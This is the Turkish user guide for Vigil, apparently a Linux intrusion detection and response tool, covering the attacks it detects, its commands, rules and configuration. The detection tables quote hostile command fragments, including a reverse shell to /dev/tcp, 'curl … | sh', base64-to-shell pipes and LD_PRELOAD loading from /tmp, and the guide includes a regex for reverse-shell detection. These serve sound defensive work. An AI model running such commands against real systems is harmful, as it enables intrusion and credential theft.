# Vigil: kullanım kılavuzu

[English](GUIDE.md) · [README](../README.md) · [Tehdit modeli](THREAT_MODEL.tr.md)

Aşağıdaki yanıtlar **uygulama (enforce) modunun** yanıtlarıdır. Varsayılan
gölge modda Vigil yalnızca ne yapacağını yazar.

## Vigil nelere tepki verir

Açıklama: 🧊 dondurulur · 💀 öldürülür · ⛔ engellenir/kapatılır · 🔔 bildirilir · 🖥️/🖧 masaüstünde/sunucuda farklı davranır

### Sunucuya sızma ve uzaktan kontrol

| Senaryo | Örnek | Yanıt |
|---|---|---|
| Webshell / web sunucusunun kabuk açması | `nginx` → `sh -c …` | 🧊💀 (1. sınıf sunucular), 🔔 (uygulama sunucuları) |
| Reverse shell | `bash -i >& /dev/tcp/*****/4444`, `nc -e`, `ncat`, FIFO + `nc`, kabuğa bağlanan `openssl s_client`, `awk` `/inet/tcp/` | 🧊💀 |
| İndirilip kabukta çalıştırma | `curl … \| sh`, `wget -O- … \| bash` | 🧊 |
| Base64 ile gizlenmiş komutlar | sunucu altında `echo … \| base64 -d \| sh` | 🧊 |
| Sunucu altındaki kabuğun dışarı bağlanması | `bash` → internetteki bir IP | 🧊 |
| Sunucudan yetki yükseltme | web sunucusu altında `sudo`, `su`, `pkexec`, `doas` | 🧊 |
| Sunucudan kalıcılık kurma | yeni kullanıcı, SSH `authorized_keys`, cron, systemd servisi, kabuk başlangıç dosyaları | 🧊 |
| Kabuğu TTY'ye yükseltme | `python -c 'pty.spawn(…)'`, `script -c` | 🧊 |
| Sunucunun keşif aracı çalıştırması | `nginx`/`apache` altında yorumlayıcı, indirici, netcat, tarayıcı | 🧊 |
| Konteynerden kaçış | konteyner içinden `nsenter -t 1` | 🧊 |
| SSH parolası deneme | bir adresten 10 dakikada 10 hatalı deneme | ⛔ adres bir saat, sonra daha uzun süre dışarıda tutulur (kendi ağınız ve giriş yaptığınız adresler asla) 🔔 |
| Web shell | web dizininde, çağıranın gönderdiğini çalıştıran sayfa; gizlenmiş olsa da | 🔔 dosya yazılır yazılmaz |
| Bir servis yeni bir şey yapıyor | sakin geçen bir haftadan sonra ilk kez internete bağlanan veritabanı | 🔔 |

### Zararlı programlar

| Senaryo | Örnek | Yanıt |
|---|---|---|
| Servislerin geçici dizinden program çalıştırması | `/tmp/x`, `/dev/shm/x` | 🧊⛔ (dosya bir daha çalışamaz; sunucuda karantinaya alınır, geri alma yerine koyar) |
| Dosyasız çalıştırma | `memfd_create` + exec | 🧊💀 |
| Silinmiş dosyanın çalışması | silinmiş bir dosyanın exec'i | 🧊 |
| Çekirdek iş parçacığı kılığı | `argv[0] = "[kworker/0:1]"` | 🧊💀 |
| Engellenen dosyayı başka yoldan çalıştırma | `ld.so /tmp/payload`, `LD_PRELOAD`, `dlopen` | ⛔ |
| `ld.so.preload` değiştirme | `/etc/ld.so.preload`'a yazma | 🧊 |
| Geçici dizinden çekirdek modülü | `insmod /tmp/rk.ko` | 🧊 🖧 / 🔔 🖥️ |
| Fidye yazılımı | bir programın belgelerinizi okuyup peş peşe üzerine yazması, silmesi ya da değiştirmesi | 🧊 yaklaşık 20 dosyadan sonra (btrfs anlık görüntüleri onları geri getirir) |
| Kalıcılık | sizin başlatmadığınız bir programın otomatik başlatma, kabuk başlangıç dosyası, systemd birimi, cron, `authorized_keys` ya da `sudoers` değiştirmesi | 🧊 `/tmp`'den ya da sunucudan / 🔔 |
| Çekirdek açığı | bir sürecin, root veren hiçbir sistem çağrısı olmadan root olması | 🧊 |
| Olağan dışı yerden çekirdek modülü ya da BPF programı | `insmod /root/rk.ko`, bellekten `init_module`, `/tmp`'deki ya da evdeki bir BPF yükleyici | 🧊 🖧 / 🔔 🖥️ |
| Çekirdek üzerinden konteynerden kaçış | konteynerin `core_pattern`, `modprobe`, `release_agent` ya da `uevent_helper` dosyasına yazması | 🧊 (başka olağan dışı program: 🔔) |
| Vigil'e müdahale | `/etc/vigil`'in ya da programlarının başka bir şey tarafından değiştirilmesi; Vigil kapalıyken değişen başlangıç ve oturum açma dosyaları | 🧊 `/tmp`'den ya da sunucudan / 🔔 |
| Geçici dizinde ya da evde setuid dosya | `chmod u+s /tmp/x` | 🧊 🖧 / 🔔 🖥️ |
| pkexec tarzı boş argv | `argc == 0` ile setuid program | 🧊 |
| Vigil kurulmadan önce çalışan saldırgan | kurulumdan önce başlamış bir reverse shell | 🔔 (bir kez değerlendirilir, otomatik müdahale edilmez) |
| Bilinen zararlı yazılım | SHA-256'sı listede olan dosya, zip, tar, .deb ve .rpm içinde de | 🧊⛔ çalışınca, ⛔ indirilenler ya da geçici dizine düşünce; desen ve YARA eşleşmeleri: 🔔 |
| USB bellek, hafıza kartı, disk görüntüsü | bellekte ya da `.iso` içinde bilinen zararlı yazılım; bağlandığı anda taranır | 🔔 (çalışırsa 🧊⛔) |
| Zararlı paketler | npm, pip, cargo, gem ya da composer kurulum betiği anahtarlarınızı okuyor ya da kimin giriş yapabileceğini değiştiriyor | 🧊 betiğin tamamı; indirme ve otomatik başlatma: 🔔 |
| Komut satırında gizli kod | `python3 -c "exec(b64decode(…))"`; Perl, PHP ve Node ile de | 🔔 (ikinci sinyal) |
| `/tmp` içinden kütüphane | PHP altında `LD_PRELOAD=/tmp/x.so`; `disable_functions` yasaklasa da komut çalıştırır | 🧊 sunucu altında / 🔔 diğer servisler |
| Disk silme | bir program kullanımdaki diske dosya sistemini atlayarak yazıyor | 🧊 |
| Tarayıcının ele geçirilmesi | zorla eklenti ve ayar: `policies/managed`, `user.js` | 🔔 (ikinci sinyal) |
| "Bunu terminale yapıştır" | `curl … \| bash`, `bash -c "$(curl …)"`, `… \| base64 -d \| sh` | betik çalışabilir; anahtar, parola ya da tarayıcı verisi okuyunca 🧊 |
| Tuş kaydediciler ve kamera | bununla tanınmayan bir program `/dev/input` okuyor ya da kamerayı açıyor | 🔔 |
| Kendi kendine yazan USB bellek | daha önce burada olmayan bir klavye | 🔔 (`new_keyboard = "hold"`: siz izin verene kadar kapalı) |
| Rootkit'ler | gizli süreçler ve çekirdek modülleri, kancalanmış çekirdek işlevleri, değiştirilmiş sistem programları | 🔔 |

### Kimlik bilgisi hırsızlığı (infostealer) — masaüstü kalkanı

| Senaryo | İzlenen dosyalar | Yanıt |
|---|---|---|
| Tarayıcı olmayan bir programın çerez ya da kayıtlı şifre okuması | Firefox (XDG `~/.config/mozilla` dahil), LibreWolf, Waterfox, Zen, Floorp, Chrome, Chromium, Brave, Vivaldi, Edge, Opera, Helium; cüzdan eklentileri | ⛔🧊 |
| Tarayıcının, anahtar aracının, parola yöneticisinin ya da oturum programının belleği | `/proc/<pid>/mem`, `process_vm_readv`, terminalden başlatılmamış bir hata ayıklayıcı | 🧊 |
| SSH özel anahtarlarının SSH dışında okunması | `~/.ssh/id_*`, `*.pem` | ⛔🧊 🖧 / 🔔 🖥️ |
| Anahtarlıklar ve şifre depoları | GNOME Keyring, KWallet, GnuPG özel anahtarları, `pass` | ⛔🧊 |
| Kripto cüzdanları | Electrum, Bitcoin Core, Exodus, Ethereum keystore | ⛔🧊 |
| Bulut ve geliştirici kimlik bilgileri | AWS, gcloud, Azure, kube, Docker, git, `gh`, `.netrc`, `.npmrc`, PyPI, Cargo, rclone | 🔔 |
| Kopyalama/eşitleme araçlarının yedek dışında gizli dosya okuması | `rsync`, `rclone`, `syncthing` | 🔔 |

⛔ Uygulama modunda çekirdek dosyayı hiç açmaz; program hiçbir şey okuyamaz, ardından dondurulur. Hangi programların okuyabileceği kuralda yazar (`rules.toml` içindeki `trusted_exe` listeleri); kendi programınızı `rules.d/` içinde aynı adlı listeye ekleyin ya da `sudo vigil exceptions add` ile tek programa izin verin. Vigil'den önce çalışmaya başlamış programlar reddedilemez. Kapsamadıkları: [tehdit modeli](THREAT_MODEL.tr.md).

Çekirdek, izlenen bir dosyanın her süreç tarafından yalnızca **ilk** açılışını bildirir. İzleme listesi güvenli kurulur: ev dizinine bırakılmış sembolik bağlantılar asla izlenmez.

### Ağ

| Senaryo | Örnek | Yanıt |
|---|---|---|
| Ağa açılan yeni port | `0.0.0.0:31337`'de dinleyen bir arka kapı | 🔔 🖥️ / ⛔ kapatılır 🖧 |
| Ağa açık veritabanı | Redis, PostgreSQL, MySQL, MongoDB, Elasticsearch, … | ⛔ kapatılır |
| Portsuz arka kapılar | ham/paket soketleri, paket soketine takılan BPF filtreleri | 🔔 |
| Netcat dinleyicisi | terminal altında olmayan `nc -l` | 🧊 🖧 / 🔔 🖥️ |
| Geçici dizinden port açma | `/tmp/x` bir port dinliyor | ⛔🧊 |
| Tünel servisleri | ngrok, Cloudflare tünelleri, localhost.run, … (TLS SNI) | 🔔 |
| Servisin dışarıdan kapı açması | bir servisin içinde `ssh -R`, `chisel`, `frpc` çalışması | 🔔 (ikinci sinyal) |
| Servisten etrafı yoklama | yerel ağı tarama, bulut anahtarları (`169.254.169.254`), `find -perm -4000`, `sudo -l` | 🔔 (ikinci sinyal) |
| Veri sızdırma servisleri | Telegram bot API, transfer.sh, dosya paylaşım ve paste siteleri | 🔔 |
| Madencilik havuzları | bilinen havuzlara DNS/TLS; `stratum+tcp://` argümanları | 🧊 🖧 / 🔔 🖥️ |
| Bağlantı seli / tarama | bir süreçten saniyede ~200'den fazla bağlantı | 🔔 |
| Saldırganın adresini engelleme | sunucudan dışarı bağlanan kabuğun ya da geçici dizindeki programın uzak ucu (bir saat; DNS sunucuları, ağ geçitleri, SSH oturumunuz ve listelediğiniz adresler asla engellenmez) | ⛔ 🖧 |
| DNS adlarının içinde veri | DNS tüneli (`iodine`, `dnscat2`) | 🔔 (ikinci sinyal) |
| Çevrimiçi olmasını istemediğiniz program | `sudo vigil net block PROGRAM` | ⛔ başlattığı her şeyle birlikte, gölge modda da |

### İz silme ve savunmayı körleştirme

| Senaryo | Örnek | Yanıt |
|---|---|---|
| Geçmiş ve kayıt silme | kabuk geçmişi, `wtmp`, `btmp`, `lastlog`, auth kayıtları | 🔔 (ikinci sinyal) |
| Savunmayı kapatma | güvenlik duvarını boşaltma, `setenforce 0`, `auditd` ya da Vigil'i durdurma | 🔔 (ikinci sinyal) |
| Açılış zincirini kurcalamak | arka kapılı initramfs, çekirdek satırına `vigil.disable=1` ya da değiştirilmiş `lsm=`, açılışta başlayacak bir servis | 🔔 onaylayana kadar alarm |
| Vigil'i öldürmek ya da içine kod enjekte etmek | bir Vigil servisine `kill -9`, `pkill vigil`, `kill -STOP`, `strace -p`, `gdb -p`; Vigil'in haritalarına `bpftool map update/delete`, programlarını koparmak; cgroup, `prlimit` ya da `renice` ile dondurmak, öldürmek, boğmak | ⛔ çekirdekte reddedilir (systemd yine durdurabilir) 🔔 |
| Vigil'i olaylarla boğma | bir exec'i gizlemek için bağlantı/bind/soket filtresi seli | güvenlik olayları ayrılmış bir çekirdek kanalında taşınır; gürültülü süreçler çekirdekte sınırlanır; kayıplar alarm üretir |
| Diski doldurma | günlüğün büyümesi | günlük bütçesi, sıkıştırma, ayrılmış alan; disk dolunca alarm |

"İkinci sinyal": tek başına zayıf bir işarettir (çoğu zaman bir yöneticinin işidir), ama başka herhangi bir bulguyla birlikte vaka kritik olur ve kapsama alınır.

## Günlük kullanım

| Komut | Ne yapar |
|---|---|
| `vigil status` | mod, servislerin bellek/CPU kullanımı, kayıp olaylar, gecikme, izlenen dosyalar |
| `vigil tui --tr` | 12 sayfalı canlı terminal görünümü: genel durum, olaylar (arama, duraklatma), vakalar, kararlar, portlar, eylemler (tek tek geri alma), istisnalar (ekle, sil), kontrol (mod, panic-off), ısınma raporu, değişen başlangıç dosyaları (geri alma), denetim, ağ (programın ağını kesme); `?` bütün tuşları gösterir |
| `vigil actions` | Vigil'in yaptığı her eylem ve hâlâ geri alınıp alınamayacağı |
| `vigil exceptions` / `sudo vigil exceptions add --case <id> --rule <kural>` | bir kuralı tek bir program için sustur (vakadan eklenirse o dosyaya sabitlenir; kabuk ve yorumlayıcılar reddedilir) |
| `vigil scan <yol>` | bilinen zararlı yazılım ara (SHA-256 listesi, bayt imzaları); `vigil-scan.service` aynısını çalışan her program, yorumlayıcıya verilen betikler ve yüklenen kütüphaneler için yapar ve bildirir. Diskin günlük, düşük öncelikli taraması: `install.sh --scan-files`. Listedeki dosya bir kez bile başlamasın: `install.sh --scan-before-start` (her program başlangıcı denetimi bekler; en çok 0,2 sn, dosya başına bir kez). Kendi hash'lerin: `/etc/vigil/hashes.txt` |
| `vigil signatures` / `sudo vigil signatures update` | bilinen zararlı listeleri (ESET, Florian Roth): kaynağı ve yaşı; şimdi indir. `sudo vigil signatures allow <dosya>`: bu dosya sorunsuz, bir daha bildirme. `vigil-notify` günde bir sorar (Evet/Hayır, sonra yönetici parolası); bu makineden hiçbir şey gönderilmez. Kaynaklar: `/etc/vigil/feeds.toml` |
| `vigil net` / `sudo vigil net block <program>` / `allow` | hangi program nereyle konuşuyor; birinin ağını kes ya da geri ver |
| `sudo vigil changes [<no>]` / `sudo vigil restore <no>` | program başlatan ya da kimin giriş yapacağını belirleyen dosyalarda ne değişti; önceki sürümü geri koy |
| `sudo vigil audit` | bu makinenin zayıf ayarları ve nasıl düzeltilecekleri |
| `vigil habits` | her sistem servisi genelde ne çalıştırır, nereye bağlanır |
| `vigil keyboards` / `sudo vigil keyboards allow <no>` | takılı klavyeler; kapalı tutulan birini aç |
| `vigil <Tab>` | kabuk tamamlaması; bash, zsh ve fish için kurulur |
| `sudo vigil alerts --test` | alarmları telefonunuza ya da sohbetinize gönder (ntfy, Slack, Discord, Telegram, webhook, e-posta): hedefler `/etc/vigil/alerts.toml` içinde |
| `sudo vigil decisions verify <sıra:hash>` | size gelen bir uyarıda adı geçen kayıt günlükte hâlâ aynı mı? |
| `sudo vigil assess` | makinenin Vigil kurulmadan önce ele geçirilmiş olabileceğine dair izleri ara |
| `vigil boot` / `sudo vigil boot accept` | bir sonraki açılışta çalışacak olanlar (çekirdek, initramfs, önyükleyici, komut satırı, açılış servisleri) onaylanan temelle karşılaştırılır; çekirdek güncellemesinden sonra onaylayın |
| `vigil report` | ısınma raporu: Vigil'in son 7 günde verdiği kararlar, istisna komutuyla birlikte olası yanlış alarmlar ve uygulama moduna hazır olup olmadığı |
| `vigil cases` / `vigil case <id>` | gruplanmış bulgular ve yapılanlar |
| `vigil decisions --tr` | Türkçe özetli karar günlüğü |
| `vigil case <id> --export llm` | maskelenmiş bir paket (kullanıcı adı, ev dizini, makine adı, iç IP ve gizli bilgi yok): herhangi bir LLM'e yapıştırıp "bu tehlikeli mi?" diye sorabilirsiniz |
| `vigil ports` | kim nerede dinliyor, Vigil nasıl sınıflandırıyor |
| `sudo vigil undo --case <id>` | Vigil'in bir vaka için yaptığı her şeyi geri al |
| `sudo vigil approve <id>` / `--case <id>` | Vigil'in beklettiği eylemleri uygula: aynı anda çok fazla tespit ya da koruma listenizdeki bir program |
| `sudo vigil snapshots` / `restore <yol>` | btrfs anlık görüntülerini listele; birinden dosya ya da dizin kopyala (hiçbir şeyin üzerine yazılmaz) |
| `sudo vigil mode enforce` / `shadow` | mod değiştir |
| `sudo vigil profile desktop` / `server` | profili çalışırken değiştir (TUI Kontrol sekmesinde `r`) |
| `sudo vigil panic-off` | her eylemi geri al ve gölge moda dön |
| `vigil doctor` | çekirdekte gerekenler var mı, Vigil servisleri çalışıyor mu |
| `vigil rules` | her kural, durumu (varsayılan, yalnızca bildir, kapalı); değiştirilmiş kuralda değiştiren dosya da yazar |
| `vigil-gui` | masaüstü uygulaması: genel bakış, etkinlik (geri al, "bu program için sorun değil", "yalnızca bildir"), ayarlar (mod, profil, tavan, kural başına); her değişiklik parola sorar |

Okuma komutları `vigil-view` grubundakiler için `sudo`'suz çalışır; durumu değiştiren her şey root ister.

## Kurallar

Kurallar, küçük bir dilde yazılmış koşullu TOML kayıtlarıdır; Vigil başlarken denetlenir (bilinmeyen alanlar, tür hataları ve taklit edilebilir yollara dayanan istisnalar reddedilir):

```toml
[[rule]]
id = "pipe_reverse_shell"
title = "A network client is piped into a shell (reverse shell)"
title_tr = "Bir ağ istemcisi kabuğa bağlanıyor (reverse shell)"
on = "exec"            # exec | connect | bind | listen | file_access | dns | tls
severity = "critical"
when = 'shell and argv matches "(^|[;&|(]\s*)(\S*/)?(telnet|nc|ncat|netcat|openssl\s+s_client)\s[^|;&]*\|\s*(\S*/)?(sh|bash|dash|zsh|ash)\b"'
respond = ["freeze", "kill"]
```

- Hazır kurallar: `/etc/vigil/rules.toml` (güncellemede değişir).
- Kendi kurallarınız, listeleriniz ve istisnalarınız: `/etc/vigil/rules.d/*.toml` (korunur); hazır bir kuralı `disable = ["kural_id"]` ile kapatın ya da `notify_only = ["kural_id"]` ile yalnızca bildirsin (son dosya geçerlidir). Masaüstü uygulaması seçimlerini `rules.d/90-gui.toml` dosyasına yazar.
- Yeniden başlatmadan önce denetleyin: `sudo vigil-core --check-config`.
- Dilin tanımı: [faz 1C tasarımı](specs/2026-12-08-phase-1c-rules-design.md).

## Yapılandırma dosyaları

| Dosya | Amaç |
|---|---|
| `/etc/vigil/vigil.toml` | mod, profil (masaüstü/sunucu), disk bütçeleri, `block_addr_ttl_minutes` |
| `/etc/vigil/rules.toml`, `rules.d/` | davranış kuralları |
| `/etc/vigil/ports.toml` | izinli portlar, veritabanı portları, ham soket açabilecek programlar, UDP istemci programları |
| `/etc/vigil/watch.toml` | her ev dizininde izlenen hassas dosyalar |
| `/etc/vigil/snapshots.toml` | btrfs anlık görüntüleri: hangi yollar, kaç tane saklanacağı |
| `/etc/vigil/scan.toml` | tarayıcının izlediği ve her gün taradığı dizinler |
| `/etc/vigil/alerts.toml` | alarmların gönderileceği yerler (siz bir hedef yazana kadar boş) |
| `/etc/vigil/protected.toml` | Vigil'in asla dokunmayacağı süreçler ve yollar; `addrs`: asla engellenmeyecek adresler ve aralıklar |

## Güvenlik ve geri alma

- **Önce gölge mod.** Varsayılan kurulum asla müdahale etmez; bir hafta çalıştırın, `vigil mode enforce`'tan önce `sudo scripts/shadow-report.sh` çıktısını okuyun.
- **Her şeyi geri alın.** `vigil undo --case <id>` ya da `vigil panic-off`. Dondurmalar yeniden başlatmalardan sonra da sürer; öldürmeler kalıcıdır ve kaydedilir.
- **Açılış anahtarı.** Çekirdek satırında `vigil.disable=1`: Vigil'in bütün servisleri hiçbir şey yapmadan çıkar.
- **Sensör durursa bütün engeller kalkar.** Hiçbir eBPF programı ya da map'i sabitlenmez.
- **Vigil kendini korur, yönetim systemd'de kalır.** systemd dışından gelen sinyaller ve ptrace reddedilir (bir Vigil servisine `sudo kill` "Operation not permitted" der); `systemctl stop|restart vigil-*` kullanın.
- **Kuralı kapatmak yerine istisna.** Bir yanlış alarm TUI'den (vakada `x`) ya da `vigil exceptions add` ile yalnızca o program için istisna yapılabilir; her istisna kaydedilir ve kaldırılabilir.
- **Korunan varlıklar.** Oturumunuz, sshd, systemd ve Vigil'in kendisi asla dondurulmaz ya da öldürülmez; yönetim portu (22) asla kapatılmaz; sistem programları ve kütüphaneleri asla exec engeline alınmaz.
- **Masaüstü profili yumuşaktır.** Masaüstünde bir insanın elle yapabileceği şeyler yalnızca bildirilir.

## Seçenekler, güncelleme, kaldırma

**Anlık görüntüler (btrfs, isteğe bağlı):** kurulum betiğine `--snapshots` ekleyin; `/home` için saatlik, salt okunur anlık görüntüler alınır ve fidye yazılımının dondurulmadan önce yok ettiği dosyalar geri getirilebilir. Silinen dosyaların yerini bir haftaya kadar tutarlar.

**Masaüstü uygulaması (isteğe bağlı):** `cargo build --release -p vigil-gui`, sonra kurulum komutuna `--gui` ekleyin. `vigil-gui` Vigil'in ne yaptığını (gölge modda ne yapacağını) gösterir, geri alır ve her kuralı varsayılan, yalnızca bildir ya da kapalı yapmanızı sağlar; her değişiklik polkit ile parolanızı sorar. Dil `LANG`'dan gelir, uygulamadan da değiştirilebilir.

Kurulumun sonunda önceden sızıldığına dair izler aranır (`vigil assess`: önyükleme kütüphaneleri, fazladan root hesapları, geçici dizinden çalışan programlar, kod indiren cron görevleri ve servisler, `/tmp` içindeki setuid dosyalar, …) ve sonuç `/var/log/vigil-assessment.json` dosyasına yazılır. Hiçbir şey değiştirilmez.

**Güncelleme:** çekin, derleyin, kurulumu yeniden çalıştırın. Düzenlediğiniz yapılandırma dosyaları korunur (yeni sürüm yanına `*.new` olarak yazılır); değiştirmek için `--update-config` ekleyin.

**Kaldırma:** `sudo packaging/uninstall.sh` (`/etc/vigil` ve karar günlüğü kalır) ya da `sudo packaging/uninstall.sh --purge`.
